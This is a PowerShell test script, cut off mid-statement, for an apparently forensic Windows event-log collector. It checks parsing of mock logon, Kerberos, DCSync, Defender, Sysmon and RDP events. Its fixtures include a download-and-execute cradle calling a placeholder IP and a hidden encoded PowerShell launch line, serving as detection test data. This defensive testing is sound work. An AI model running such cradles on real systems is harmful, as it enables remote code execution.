# Unit checks for the collector's own functions, run against mock events.
#
# The collector's helpers live inside its collection scriptblock (they have to: the
# scriptblock is what runs on a remote host over WinRM). This script pulls those function
# definitions out of the collector's syntax tree, defines them here, and feeds them events
# shaped like the EventLogRecord objects Get-WinEvent returns. It runs under Windows
# PowerShell 5.1 (the collector's target) and PowerShell 7. Called by tests/test_afa.py.
#
# Output: one line per check ("ok <name>" or "FAIL <name>: <why>"); exit code 1 on failure.
param([string]$Collector = (Join-Path $PSScriptRoot '..\collector\Invoke-AfaCollect.ps1'))

$ErrorActionPreference = 'Stop'
$tokens = $null; $errors = $null
$ast = [System.Management.Automation.Language.Parser]::ParseFile((Resolve-Path $Collector), [ref]$tokens, [ref]$errors)
if ($errors.Count) { Write-Output "FAIL parse: $($errors[0].Message)"; exit 1 }

# the collection scriptblock: `$CollectCore = { ... }`
$core = $ast.Find({ param($n) $n -is [System.Management.Automation.Language.AssignmentStatementAst] -and
                    "$($n.Left)" -eq '$CollectCore' }, $true)
$body = $core.Right.Expression.ScriptBlock
foreach ($fn in $body.FindAll({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] }, $true)) {
  . ([scriptblock]::Create($fn.Extent.Text))
}
# the labels and log names the functions read from the scriptblock's scope
foreach ($st in $body.EndBlock.Statements) {
  if ($st -is [System.Management.Automation.Language.AssignmentStatementAst] -and
      "$($st.Left)" -in @('$EventLabels', '$RdpLog', '$TaskLog', '$DefenderLog', '$RcmLog', '$CiLog', '$LsmLog', '$ClassicPsLog',
                          '$ReplicationRights', '$AppendedRx', '$OrdinarySecond', '$SafeRemoteKeys', '$KnownSecretKeys')) { . ([scriptblock]::Create($st.Extent.Text)) }
}
# the targets table and builtin SIDs from the top of the script
foreach ($st in $ast.EndBlock.Statements) {
  if ($st -is [System.Management.Automation.Language.AssignmentStatementAst] -and
      "$($st.Left)" -in @('$BuiltinSids', '$NotBuiltin', '$SysmonChannel', '$EventTargets', '$CollectorVersion', '$ToolNames')) { . ([scriptblock]::Create($st.Extent.Text)) }
}

$script:failed = 0
function Check([string]$name, [scriptblock]$test) {
  try {
    $r = & $test
    if ($r -eq $true) { Write-Output "ok $name" } else { $script:failed++; Write-Output "FAIL ${name}: got $r" }
  } catch { $script:failed++; Write-Output "FAIL ${name}: $($_.Exception.Message)" }
}

# A mock of System.Diagnostics.Eventing.Reader.EventLogRecord: Id, TimeCreated, RecordId,
# ProcessId, UserId, Properties (positional values) and ToXml() (named EventData).
function New-MockEvent([int]$Id, [System.Collections.Specialized.OrderedDictionary]$Data,
                       [string]$Time = '2026-05-02T09:30:00Z', [int]$ProcessId = 4321, [string]$UserData = '') {
  $props = @($Data.Values | ForEach-Object { [pscustomobject]@{ Value = $_ } })
  $xmlData = ($Data.GetEnumerator() | ForEach-Object {
    "<Data Name=`"$($_.Key)`">$([System.Security.SecurityElement]::Escape([string]$_.Value))</Data>" }) -join ''
  $body = if ($UserData) { "<UserData>$UserData</UserData>" } else { "<EventData>$xmlData</EventData>" }
  $xml = "<Event xmlns=`"http://schemas.microsoft.com/win/2004/08/events/event`"><System><EventID>$Id</EventID></System>$body</Event>"
  $o = [pscustomobject]@{ Id = $Id; TimeCreated = ([datetime]::Parse($Time).ToUniversalTime()); RecordId = 100
                          ProcessId = $ProcessId; UserId = $null; Properties = $props; _xml = $xml }
  $o | Add-Member -MemberType ScriptMethod -Name ToXml -Value { $this._xml }
  $o | Add-Member -MemberType ScriptMethod -Name Dispose -Value { }
  return $o
}

$logon = [ordered]@{
  SubjectUserSid = 'S-1-0-0'; SubjectUserName = '-'; SubjectDomainName = '-'; SubjectLogonId = '0x0'
  TargetUserSid = 'S-1-5-21-1-2-3-1001'; TargetUserName = 'svc_backup'; TargetDomainName = 'DB-02'; TargetLogonId = '0x3e7a12'
  LogonType = '3'; LogonProcessName = 'NtLmSsp '; AuthenticationPackageName = 'NTLM'; WorkstationName = 'WEB-01'
  LogonGuid = '{00000000-0000-0000-0000-000000000000}'; TransmittedServices = '-'; LmPackageName = 'NTLM V2'; KeyLength = '128'
  ProcessId = '0x0'; ProcessName = '-'; IpAddress = '192.0.2.11'; IpPort = '49822'
}

Check 'targets: each one event ID, newest-first cap, 4624 and 4672 filtered at the source' {
  $ids = @($EventTargets | ForEach-Object { "$($_.Log)|$($_.Id)" })
  ($ids.Count -eq ($ids | Select-Object -Unique).Count) -and
  ($EventTargets | Where-Object { $_.Id -eq 4624 }).Filter -like "*TargetUserSid']!='S-1-5-18'*" -and
  @($EventTargets | Where-Object { $_.Log -like '*RDPClient*' }).Count -eq 5 -and
  @($EventTargets | Where-Object { $_.Id -in 4698, 4699 -and $_.Log -eq 'Security' }).Count -eq 2 -and
  $CollectorVersion -eq '2.16.0'
}

Check 'v2.8 targets: DC authentication, directory, shares, Defender, inbound RDP, classic PowerShell' {
  $want = @('Security|4728', 'Security|4756', 'Security|4738', 'Security|4724', 'Security|4768', 'Security|4769',
            'Security|4771', 'Security|4776', 'Security|4662', 'Security|5136', 'Security|5140', 'Security|5145',
            "$DefenderLog|1116", "$DefenderLog|1117", "$DefenderLog|5001", "$DefenderLog|5007",
            "$RcmLog|1149", "$LsmLog|21", "$LsmLog|24", "$LsmLog|25", "$ClassicPsLog|400")
  $have = @($EventTargets | ForEach-Object { "$($_.Log)|$($_.Id)" })
  (@($want | Where-Object { $have -notcontains $_ }).Count -eq 0) -and
  # busy DC events count computer accounts instead of keeping them
  (@($EventTargets | Where-Object { $_.Id -in 4768, 4769, 4771, 4776, 4662, 5140, 5145 -and $null -eq $_.ComputerAccountIdx }).Count -eq 0)
}

Check 'sysmon targets: present, tagged Sysmon, all on the Sysmon channel (gated, never Security/System)' {
  @($EventTargets | Where-Object { $_.Sysmon }).Count -ge 15 -and
  @($EventTargets | Where-Object { $_.Sysmon -and $_.Log -ne $SysmonChannel }).Count -eq 0 -and
  @($EventTargets | Where-Object { $_.Sysmon -and $_.Id -in 7,8,10,25 }).Count -eq 4 -and
  @($EventTargets | Where-Object { -not $_.Sysmon -and $_.Log -eq $SysmonChannel }).Count -eq 0
}

Check '4624: account, domain, auth package, logon process, logon id, source' {
  $e = ConvertTo-AfaEvent (New-MockEvent 4624 $logon) 'Security'
  ($e.user -eq 'svc_backup') -and ($e.target_domain -eq 'DB-02') -and ($e.auth_package -eq 'NTLM') -and
  ($e.logon_process -eq 'NtLmSsp') -and ($e.logon_id -eq '0x3e7a12') -and ($e.logon_type -eq '3') -and
  ($e.src_ip -eq '192.0.2.11') -and ($e.src_host -eq 'WEB-01') -and ($e.ts -like '2026-05-02T09:30:00*') -and
  ($e.detail -eq 'An account was successfully logged on (account: DB-02\svc_backup, type 3, NTLM) from WEB-01') -and
  ($e.process -eq '')
}

Check '4624: every key present, loopback source dropped' {
  $l = [ordered]@{}; foreach ($k in $logon.Keys) { $l[$k] = $logon[$k] }
  $l.IpAddress = '127.0.0.1'; $l.WorkstationName = '-'
  $e = ConvertTo-AfaEvent (New-MockEvent 4624 $l) 'Security'
  $keys = 'ts event_id channel computer user process parent_process cmdline dst_ip detail logon_type src_ip src_host subject_user target_host target_info net_address service_name target_domain auth_package logon_process logon_id subject_logon_id task_name client_process_id rpc_locality account_hash record_id provider status encryption_type properties target_file' -split ' '
  (@($keys | Where-Object { -not $e.Contains($_) }).Count -eq 0) -and ($e.src_ip -eq '') -and ($e.src_host -eq '') -and
  ($e.record_id -eq 100)
}

Check '4648: the source side, with the domain of the credentials used' {
  $d = [ordered]@{ SubjectUserSid = 'S-1-5-21-9'; SubjectUserName = 'jdoe'; SubjectDomainName = 'WEB-01'; SubjectLogonId = '0x1a2b'
    LogonGuid = '{0}'; TargetUserName = 'svc_backup'; TargetDomainName = 'DB-02'; TargetLogonGuid = '{0}'
    TargetServerName = 'DB-02'; TargetInfo = 'cifs/DB-02'; ProcessId = '0x10'; ProcessName = 'C:\Users\Public\PsExec.exe'
    IpAddress = '192.0.2.12'; IpPort = '445' }
  $e = ConvertTo-AfaEvent (New-MockEvent 4648 $d) 'Security'
  ($e.user -eq 'svc_backup') -and ($e.target_domain -eq 'DB-02') -and ($e.subject_user -eq 'jdoe') -and
  ($e.subject_logon_id -eq '0x1a2b') -and ($e.target_host -eq 'DB-02') -and ($e.target_info -eq 'cifs/DB-02') -and
  ($e.process -eq 'PsExec.exe') -and ($e.net_address -eq '192.0.2.12')
}

Check '4688: the account the process runs as, and its logon session' {
  $d = [ordered]@{ SubjectUserSid = 'S-1-5-18'; SubjectUserName = 'DB-02$'; SubjectDomainName = 'CORP'; SubjectLogonId = '0x3e7'
    NewProcessId = '0x1f4'; NewProcessName = 'C:\Windows\System32\mmc.exe'; TokenElevationType = '%%1936'; ProcessId = '0x2c0'
    CommandLine = 'C:\Windows\system32\mmc.exe -Embedding'; TargetUserSid = 'S-1-5-21-1'; TargetUserName = 'svc_backup'
    TargetDomainName = 'CORP'; TargetLogonId = '0x9f00aa'; ParentProcessName = 'C:\Windows\System32\svchost.exe'; MandatoryLabel = 'S-1-16-12288' }
  $e = ConvertTo-AfaEvent (New-MockEvent 4688 $d) 'Security'
  ($e.process -eq 'mmc.exe') -and ($e.parent_process -eq 'svchost.exe') -and ($e.user -eq 'svc_backup') -and
  ($e.logon_id -eq '0x9f00aa') -and ($e.subject_logon_id -eq '0x3e7') -and ($e.cmdline -like '*-Embedding')
}

Check '4698: task name, what it runs, who created it, how the RPC call arrived' {
  $task = '<?xml version="1.0" encoding="UTF-16"?><Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task"><RegistrationInfo><Author>CORP\svc_backup</Author></RegistrationInfo><Principals><Principal id="Author"><UserId>S-1-5-18</UserId></Principal></Principals><Actions Context="Author"><Exec><Command>C:\Windows\Temp\u.exe</Command><Arguments>-q</Arguments></Exec></Actions></Task>'
  $d = [ordered]@{ SubjectUserSid = 'S-1-5-21-1'; SubjectUserName = 'svc_backup'; SubjectDomainName = 'CORP'; SubjectLogonId = '0x9f00aa'
    TaskName = '\Updater'; TaskContent = $task; ClientProcessStartKey = '0'; ClientProcessId = '0'; ParentProcessId = '0'
    RpcCallClientLocality = '0'; FQDN = 'DB-02.corp.example' }
  $e = ConvertTo-AfaEvent (New-MockEvent 4698 $d) 'Security'
  ($e.task_name -eq '\Updater') -and ($e.cmdline -eq 'C:\Windows\Temp\u.exe -q') -and ($e.process -eq 'u.exe') -and
  ($e.subject_user -eq 'svc_backup') -and ($e.subject_logon_id -eq '0x9f00aa') -and ($e.client_process_id -eq '0') -and
  ($e.rpc_locality -eq '0') -and ($e.target_info -eq 'CORP\svc_backup') -and
  ($e.detail -eq 'A scheduled task was created: \Updater -> C:\Windows\Temp\u.exe -q (by svc_backup)')
}

Check '4697: the installer and its logon session' {
  $d = [ordered]@{ SubjectUserSid = 'S-1-5-21-1'; SubjectUserName = 'svc_backup'; SubjectDomainName = 'DB-02'; SubjectLogonId = '0x3e7a12'
    ServiceName = 'PSEXESVC'; ServiceFileName = '%SystemRoot%\PSEXESVC.exe'; ServiceType = '0x10'; ServiceStartType = '3'; ServiceAccount = 'LocalSystem' }
  $e = ConvertTo-AfaEvent (New-MockEvent 4697 $d) 'Security'
  ($e.service_name -eq 'PSEXESVC') -and ($e.subject_logon_id -eq '0x3e7a12') -and ($e.process -eq 'PSEXESVC.exe') -and ($e.user -eq 'LocalSystem')
}

Check '1102: who cleared the log (UserData, not EventData)' {
  $ud = '<LogFileCleared xmlns="http://manifests.microsoft.com/win/2004/08/windows/eventlog"><SubjectUserSid>S-1-5-21-1</SubjectUserSid><SubjectUserName>jdoe</SubjectUserName><SubjectDomainName>WEB-01</SubjectDomainName><SubjectLogonId>0x1a2b</SubjectLogonId></LogFileCleared>'
  $e = ConvertTo-AfaEvent (New-MockEvent 1102 ([ordered]@{}) -UserData $ud) 'Security'
  ($e.subject_user -eq 'jdoe') -and ($e.subject_logon_id -eq '0x1a2b') -and ($e.detail -eq 'The audit log was cleared')
}

Check '4104: the script text is kept, the detail is one line' {
  $d = [ordered]@{ MessageNumber = '1'; MessageTotal = '1'; ScriptBlockText = "IEX (New-Object Net.WebClient)`r`n  .DownloadString('http://198.51.100.5/a')"; ScriptBlockId = '{1}'; Path = '' }
  $e = ConvertTo-AfaEvent (New-MockEvent 4104 $d) 'Microsoft-Windows-PowerShell/Operational'
  ($e.cmdline -like 'IEX*DownloadString*') -and ($e.detail -eq "ScriptBlock: IEX (New-Object Net.WebClient) .DownloadString('http://198.51.100.5/a')") -and ($e.process -eq '')
}

Check 'RDP client: server, address, user-name hash' {
  $rdp = 'Microsoft-Windows-TerminalServices-RDPClient/Operational'
  $a = ConvertTo-AfaEvent (New-MockEvent 1024 ([ordered]@{ Name = 'Server Name'; Value = 'DB-02' })) $rdp
  $b = ConvertTo-AfaEvent (New-MockEvent 1102 ([ordered]@{ Name = 'Server Address'; Value = '192.0.2.12' })) $rdp
  $c = ConvertTo-AfaEvent (New-MockEvent 1029 ([ordered]@{ TraceMessage = 'UmTGMgTFbA35+PSgMOoZ2ToPpAK+awC010ZOYWQQIfc=-' })) $rdp
  ($a.target_host -eq 'DB-02') -and ($b.net_address -eq '192.0.2.12') -and
  ($c.account_hash -eq 'UmTGMgTFbA35+PSgMOoZ2ToPpAK+awC010ZOYWQQIfc=-') -and ($a.channel -eq $rdp) -and ($a.event_id -eq 1024)
}

Check 'combination keys: positions for busy IDs, names for the rest' {
  $t = $EventTargets | Where-Object { $_.Id -eq 4624 } | Select-Object -First 1
  $k = Get-ComboKey $t (New-MockEvent 4624 $logon)
  $t2 = $EventTargets | Where-Object { $_.Id -eq 4698 } | Select-Object -First 1
  $k2 = Get-ComboKey $t2 (New-MockEvent 4698 ([ordered]@{ SubjectUserSid = 'x'; SubjectUserName = 'a'; SubjectDomainName = 'b'; SubjectLogonId = '0x1'; TaskName = '\Updater'; TaskContent = '' }))
  ($k -eq 'svc_backup|db-02|3|192.0.2.11|web-01|ntlm') -and ($k2 -eq '\updater')
}

Check 'skip: built-in SIDs, computer accounts, the collector''s own script blocks' {
  $t = $EventTargets | Where-Object { $_.Id -eq 4624 } | Select-Object -First 1
  $sys = [ordered]@{}; foreach ($k in $logon.Keys) { $sys[$k] = $logon[$k] }; $sys.TargetUserSid = 'S-1-5-18'
  $mac = [ordered]@{}; foreach ($k in $logon.Keys) { $mac[$k] = $logon[$k] }; $mac.TargetUserName = 'DB-02$'
  $ps = $EventTargets | Where-Object { $_.Id -eq 4104 } | Select-Object -First 1
  ((Get-SkipReason $t (New-MockEvent 4624 $sys)) -eq 'builtin') -and
  ((Get-SkipReason $t (New-MockEvent 4624 $mac)) -eq 'computer') -and
  ((Get-SkipReason $t (New-MockEvent 4624 $logon)) -eq '') -and
  ((Get-SkipReason $ps (New-MockEvent 4104 ([ordered]@{ ScriptBlockText = 'x' }) -ProcessId $PID)) -eq 'self') -and
  ((Get-SkipReason $ps (New-MockEvent 4104 ([ordered]@{ ScriptBlockText = 'x' }) -ProcessId 1)) -eq '')
}

Check 'image name of a service or task command' {
  ((Get-ImageName '"C:\Program Files\App X\svc.exe" -run') -eq 'svc.exe') -and ((Get-ImageName '%COMSPEC% /Q /c whoami') -eq 'cmd.exe') -and
  ((Get-ImageName '%SystemRoot%\PSEXESVC.exe') -eq 'PSEXESVC.exe')
}

Check 'JSON files are always arrays (empty, one item, many)' {
  $e0 = ConvertTo-Json -InputObject @(@() | Where-Object { $null -ne $_ }) -Depth 6
  $e1 = ConvertTo-Json -InputObject @(@([ordered]@{ a = 1 }) | Where-Object { $null -ne $_ }) -Depth 6
  ($e0 -replace '\s', '') -eq '[]' -and ($e1 -replace '\s', '') -eq '[{"a":1}]'
}

Check 'sysmon 8: CreateRemoteThread read from its own EventData (source, target, start)' {
  $e8 = [ordered]@{ UtcTime = '2026-05-02 09:31:00.123'; SourceProcessGuid = '{aa}'; SourceProcessId = '4444'
    SourceImage = 'C:\Users\Public\a.exe'; TargetProcessGuid = '{bb}'; TargetProcessId = '600'
    TargetImage = 'C:\Windows\System32\lsass.exe'; NewThreadId = '7'; StartAddress = '0x1A2B3C'; StartModule = ''; StartFunction = '' }
  $r = ConvertTo-AfaSysmonEvent (New-MockEvent 8 $e8)
  ($r.channel -eq 'sysmon') -and ($r.event_id -eq 8) -and ($r.source_image -eq 'C:\Users\Public\a.exe') -and
  ($r.target_image -eq 'C:\Windows\System32\lsass.exe') -and ($r.start_address -eq '0x1A2B3C') -and
  ($r.detail -like 'CreateRemoteThread*lsass.exe*')
}

Check 'sysmon 7: ImageLoad carries the module path, signature and SHA-256' {
  $e7 = [ordered]@{ UtcTime = '2026-05-02 09:32:00.000'; ProcessId = '5555'; Image = 'C:\Program Files\App\app.exe'
    ImageLoaded = 'C:\Users\Public\version.dll'; Signed = 'false'; SignatureStatus = 'Unavailable'
    Hashes = 'SHA256=ABCDEF0123456789ABCDEF0123456789ABCDEF0123456789ABCDEF0123456789,IMPHASH=00' }
  $r = ConvertTo-AfaSysmonEvent (New-MockEvent 7 $e7)
  ($r.image_loaded -eq 'C:\Users\Public\version.dll') -and ($r.signed -eq 'false') -and
  ($r.sha256 -eq 'ABCDEF0123456789ABCDEF0123456789ABCDEF0123456789ABCDEF0123456789') -and
  ($r.detail -like 'Image loaded: *version.dll*into*app.exe*')
}

Check 'sysmon self-skip: the collector''s own process id is set aside' {
  $t7 = $EventTargets | Where-Object { $_.Sysmon -and $_.Id -eq 7 } | Select-Object -First 1
  $mine = [ordered]@{ ProcessId = "$PID"; Image = 'x'; ImageLoaded = 'y' }
  $other = [ordered]@{ ProcessId = '1'; Image = 'x'; ImageLoaded = 'y' }
  ((Get-SkipReason $t7 (New-MockEvent 7 $mine)) -eq 'self') -and
  ((Get-SkipReason $t7 (New-MockEvent 7 $other)) -eq '')
}

Check '4769: service ticket, its encryption type, the requester and source (IPv4-mapped address cleaned)' {
  $d = [ordered]@{ TargetUserName = 'jdoe@CORP.EXAMPLE'; TargetDomainName = 'CORP.EXAMPLE'; ServiceName = 'svc_sql'
    ServiceSid = 'S-1-5-21-1-2-3-1105'; TicketOptions = '0x40810000'; TicketEncryptionType = '0x17'
    IpAddress = '::ffff:192.0.2.11'; IpPort = '50112'; Status = '0x0'; LogonGuid = '{0}'; TransmittedServices = '-' }
  $e = ConvertTo-AfaEvent (New-MockEvent 4769 $d) 'Security'
  ($e.user -eq 'jdoe@CORP.EXAMPLE') -and ($e.target_info -eq 'svc_sql') -and ($e.encryption_type -eq '0x17') -and
  ($e.src_ip -eq '192.0.2.11') -and ($e.status -eq '0x0') -and ($e.properties -eq 'TicketOptions=0x40810000') -and
  ($e.detail -eq 'A Kerberos service ticket was requested: jdoe@CORP.EXAMPLE for svc_sql from 192.0.2.11, encryption 0x17, status 0x0')
}

Check '4769 / 4768: computer accounts are counted, not kept (also as HOST$@REALM)' {
  $t69 = $EventTargets | Where-Object { $_.Id -eq 4769 } | Select-Object -First 1
  $t68 = $EventTargets | Where-Object { $_.Id -eq 4768 } | Select-Object -First 1
  $mac = [ordered]@{ TargetUserName = 'WEB-01$@CORP.EXAMPLE'; TargetDomainName = 'CORP.EXAMPLE'; ServiceName = 'krbtgt' }
  $usr = [ordered]@{ TargetUserName = 'jdoe@CORP.EXAMPLE'; TargetDomainName = 'CORP.EXAMPLE'; ServiceName = 'svc_sql' }
  ((Get-SkipReason $t69 (New-MockEvent 4769 $mac)) -eq 'computer') -and ((Get-SkipReason $t69 (New-MockEvent 4769 $usr)) -eq '') -and
  ((Get-SkipReason $t68 (New-MockEvent 4768 ([ordered]@{ TargetUserName = 'DC-01$' }))) -eq 'computer')
}

Check '4776 and 4771: NTLM validation and Kerberos pre-auth failure, with their status codes' {
  $a = ConvertTo-AfaEvent (New-MockEvent 4776 ([ordered]@{ PackageName = 'MICROSOFT_AUTHENTICATION_PACKAGE_V1_0'
         TargetUserName = 'admin'; Workstation = 'WEB-01'; Status = '0xc000006a' })) 'Security'
  $b = ConvertTo-AfaEvent (New-MockEvent 4771 ([ordered]@{ TargetUserName = 'admin'; TargetSid = 'S-1-5-21-1'; ServiceName = 'krbtgt/CORP'
         TicketOptions = '0x40810010'; Status = '0x18'; PreAuthType = '2'; IpAddress = '::ffff:192.0.2.50'; IpPort = '5000' })) 'Security'
  ($a.user -eq 'admin') -and ($a.src_host -eq 'WEB-01') -and ($a.status -eq '0xc000006a') -and ($a.detail -like '*admin from WEB-01, status 0xc000006a') -and
  ($b.status -eq '0x18') -and ($b.src_ip -eq '192.0.2.50') -and ($b.encryption_type -eq '') -and ($b.properties -eq 'TicketOptions=0x40810010; PreAuthType=2')
}

Check '4662: the replication rights a DCSync asks for are named from their GUIDs' {
  $d = [ordered]@{ SubjectUserSid = 'S-1-5-21-1'; SubjectUserName = 'svc_backup'; SubjectDomainName = 'CORP'; SubjectLogonId = '0x9f'
    ObjectServer = 'DS'; ObjectType = '%{19195a5b-6da0-11d0-afd3-00c04fd930c9}'; ObjectName = '%{a1b2}'; OperationType = 'Object Access'
    HandleId = '0x0'; AccessList = '%%7688'; AccessMask = '0x100'
    Properties = "%%7688`r`n{1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}`r`n{19195a5b-6da0-11d0-afd3-00c04fd930c9}"; AdditionalInfo = '-'; AdditionalInfo2 = '' }
  $e = ConvertTo-AfaEvent (New-MockEvent 4662 $d) 'Security'
  ($e.subject_user -eq 'svc_backup') -and ($e.user -eq 'svc_backup') -and ($e.properties -like '*1131f6ad*') -and
  ($e.detail -like '*(replication rights: DS-Replication-Get-Changes-All)')
}

Check '5136: which attribute of which object changed, added or deleted' {
  $d = [ordered]@{ OpCorrelationID = '{1}'; AppCorrelationID = '-'; SubjectUserSid = 'S-1-5-21-1'; SubjectUserName = 'svc_backup'
    SubjectDomainName = 'CORP'; SubjectLogonId = '0x9f'; DSName = 'corp.example'; DSType = '%%14676'
    ObjectDN = 'CN={31B2F340-016D-11D2-945F-00C04FB984F9},CN=Policies,CN=System,DC=corp,DC=example'; ObjectGUID = '{2}'
    ObjectClass = 'groupPolicyContainer'; AttributeLDAPDisplayName = 'versionNumber'; AttributeSyntaxOID = '2.5.5.9'
    AttributeValue = '65538'; OperationType = '%%14674' }
  $e = ConvertTo-AfaEvent (New-MockEvent 5136 $d) 'Security'
  ($e.target_info -like 'CN={31B2F340*Policies*') -and ($e.properties -eq 'Value Added versionNumber=65538 (class groupPolicyContainer)') -and
  ($e.subject_user -eq 'svc_backup')
}

Check '5140 / 5145: who touched which share and file, from where' {
  $d = [ordered]@{ SubjectUserSid = 'S-1-5-21-1'; SubjectUserName = 'svc_backup'; SubjectDomainName = 'CORP'; SubjectLogonId = '0x9f'
    ObjectType = 'File'; IpAddress = '::ffff:192.0.2.11'; IpPort = '50200'; ShareName = '\\*\Finance'; ShareLocalPath = '\??\D:\Finance'
    RelativeTargetName = 'Q3\ledger.xlsx'; AccessMask = '0x120089'; AccessList = '%%1538'; AccessReason = '-' }
  $e = ConvertTo-AfaEvent (New-MockEvent 5145 $d) 'Security'
  ($e.user -eq 'svc_backup') -and ($e.src_ip -eq '192.0.2.11') -and ($e.target_info -eq '\\*\Finance') -and
  ($e.target_file -eq 'Q3\ledger.xlsx') -and ($e.properties -like 'ShareLocalPath=*D:\Finance; AccessMask=0x120089') -and
  ($e.detail -like '*\\*\Finance\Q3\ledger.xlsx by svc_backup from 192.0.2.11')
}

Check '4728 / 4738: a privileged group add keeps the group SID; an account change keeps only what changed' {
  $g = ConvertTo-AfaEvent (New-MockEvent 4728 ([ordered]@{ MemberName = 'CN=svc_backup,CN=Users,DC=corp,DC=example'; MemberSid = 'S-1-5-21-1-2-3-1104'
         TargetUserName = 'Domain Admins'; TargetDomainName = 'CORP'; TargetSid = 'S-1-5-21-1-2-3-512'; SubjectUserSid = 'S-1-5-21-1'
         SubjectUserName = 'admin'; SubjectDomainName = 'CORP'; SubjectLogonId = '0x77'; PrivilegeList = '-' })) 'Security'
  $c = ConvertTo-AfaEvent (New-MockEvent 4738 ([ordered]@{ Dummy = '-'; TargetUserName = 'svc_backup'; TargetDomainName = 'CORP'; TargetSid = 'S-1'
         SubjectUserSid = 'S-1'; SubjectUserName = 'admin'; SubjectDomainName = 'CORP'; SubjectLogonId = '0x77'; PrivilegeList = '-'
         SamAccountName = '-'; DisplayName = '%%1793'; PasswordLastSet = '5/2/2026 9:40:01 AM'; UserAccountControl = '%%2089' })) 'Security'
  ($g.user -eq 'CN=svc_backup,CN=Users,DC=corp,DC=example') -and ($g.target_info -eq 'Domain Admins') -and
  ($g.properties -eq 'TargetSid=S-1-5-21-1-2-3-512') -and ($g.detail -like '*global group: CN=svc_backup*-> Domain Admins') -and
  ($c.user -eq 'svc_backup') -and ($c.subject_user -eq 'admin') -and ($c.properties -eq 'PasswordLastSet=5/2/2026 9:40:01 AM; UserAccountControl=%%2089')
}

Check 'Defender 1116 / 5007: threat, path, process; an exclusion is called out' {
  $det = [ordered]@{ 'Product Name' = 'Microsoft Defender Antivirus'; 'Detection ID' = '{9}'; 'Threat Name' = 'HackTool:Win64/Mimikatz'
    'Severity Name' = 'High'; 'Category Name' = 'Tool'; 'Path' = 'file:_C:\Users\Public\m.exe'; 'Origin Name' = 'Local machine'
    'Process Name' = 'C:\Windows\explorer.exe'; 'Detection User' = 'CORP\jdoe'; 'Action Name' = 'Not Applicable' }
  $a = ConvertTo-AfaEvent (New-MockEvent 1116 $det) $DefenderLog
  $x = ConvertTo-AfaEvent (New-MockEvent 5007 ([ordered]@{ 'Product Name' = 'Microsoft Defender Antivirus'; 'Old Value' = ''
         'New Value' = 'HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\Users\Public = 0x0' })) $DefenderLog
  $off = ConvertTo-AfaEvent (New-MockEvent 5001 ([ordered]@{ 'Product Name' = 'Microsoft Defender Antivirus' })) $DefenderLog
  ($a.target_info -eq 'HackTool:Win64/Mimikatz') -and ($a.cmdline -eq 'file:_C:\Users\Public\m.exe') -and ($a.process -eq 'explorer.exe') -and
  ($a.user -eq 'CORP\jdoe') -and ($a.detail -eq 'Microsoft Defender detected HackTool:Win64/Mimikatz (High) in file:_C:\Users\Public\m.exe') -and
  ($x.detail -like '*Exclusions\Paths\C:\Users\Public = 0x0 (an exclusion)') -and
  ($off.detail -eq 'Microsoft Defender real-time protection was turned off')
}

Check 'inbound RDP: 1149 authentication and 21 session logon, read from UserData' {
  $u1149 = '<EventXML xmlns="Event_NS"><Param1>admin</Param1><Param2>CORP</Param2><Param3>192.0.2.11</Param3></EventXML>'
  $u21 = '<EventXML xmlns="Event_NS"><User>CORP\admin</User><SessionID>2</SessionID><Address>192.0.2.11</Address></EventXML>'
  $a = ConvertTo-AfaEvent (New-MockEvent 1149 ([ordered]@{ Param1 = 'admin'; Param2 = 'CORP'; Param3 = '192.0.2.11' }) -UserData $u1149) $RcmLog
  $b = ConvertTo-AfaEvent (New-MockEvent 21 ([ordered]@{ User = 'CORP\admin'; SessionID = '2'; Address = '192.0.2.11' }) -UserData $u21) $LsmLog
  ($a.user -eq 'admin') -and ($a.target_domain -eq 'CORP') -and ($a.src_ip -eq '192.0.2.11') -and
  ($a.detail -eq 'Remote Desktop network authentication succeeded: CORP\admin from 192.0.2.11') -and
  ($b.user -eq 'CORP\admin') -and ($b.logon_id -eq '2') -and ($b.src_ip -eq '192.0.2.11') -and
  ($b.detail -eq 'Remote Desktop session logon succeeded: CORP\admin from 192.0.2.11 (session 2)')
}

Check 'classic PowerShell 400: the engine''s HostApplication (the whole command line); its own engine set aside' {
  $details = "`tNewEngineState=Available`r`n`tPreviousEngineState=None`r`n`r`n`tHostName=ConsoleHost`r`n`tHostApplication=powershell.exe -nop -w hidden -enc SQBFAFgA`r`n`tEngineVersion=5.1.17763.1`r`n`tRunspaceId=1"
  $e = ConvertTo-AfaEvent (New-MockEvent 400 ([ordered]@{ NewEngineState = 'Available'; PreviousEngineState = 'None'; Details = $details })) $ClassicPsLog
  $t400 = $EventTargets | Where-Object { $_.Id -eq 400 } | Select-Object -First 1
  ($e.cmdline -eq 'powershell.exe -nop -w hidden -enc SQBFAFgA') -and ($e.process -eq 'powershell.exe') -and
  ($e.properties -eq 'EngineVersion=5.1.17763.1') -and ($e.detail -eq 'PowerShell engine started: powershell.exe -nop -w hidden -enc SQBFAFgA') -and
  ((Get-SkipReason $t400 (New-MockEvent 400 ([ordered]@{ a = '1' }) -ProcessId $PID)) -eq 'self') -and
  ((Get-SkipReason $t400 (New-MockEvent 400 ([ordered]@{ a = '1' }) -ProcessId 1)) -eq '')
}

# ---- the package writer (top level of the script, outside the collection scriptblock) ----
foreach ($fn in $ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] -and
                               $n.Name -in @('New-PackageDir', 'New-RawRecord', 'Get-LocalRawLogs', 'Write-Package') }, $false)) {
  . ([scriptblock]::Create($fn.Extent.Text))
}

Check 'package writer: a local run''s raw logs are custody-listed, hashed and described in the manifest' {
  $OutputPath = Join-Path ([System.IO.Path]::GetTempPath()) ("afa-pkgtest-" + [guid]::NewGuid().ToString('N').Substring(0, 8))
  New-Item -ItemType Directory -Force -Path $OutputPath | Out-Null
  $CaseId = 'IR-TEST'; $Operator = 'tester'; $CollectionProfile = 'quick'; $CollectorSha256 = ('A' * 64); $NoRawLogs = $false
  $dir = New-PackageDir 'WS:01'
  New-Item -ItemType Directory -Force -Path (Join-Path $dir 'evtx') | Out-Null
  $raw = Join-Path (Join-Path $dir 'evtx') 'Security.evtx'
  [System.IO.File]::WriteAllBytes($raw, [byte[]](1..64))
  $sha = (Get-FileHash -LiteralPath $raw -Algorithm SHA256).Hash
  $res = [ordered]@{
    host = [ordered]@{ computer = 'WS01'; time_source = 'x'; last_sync = 'y' }
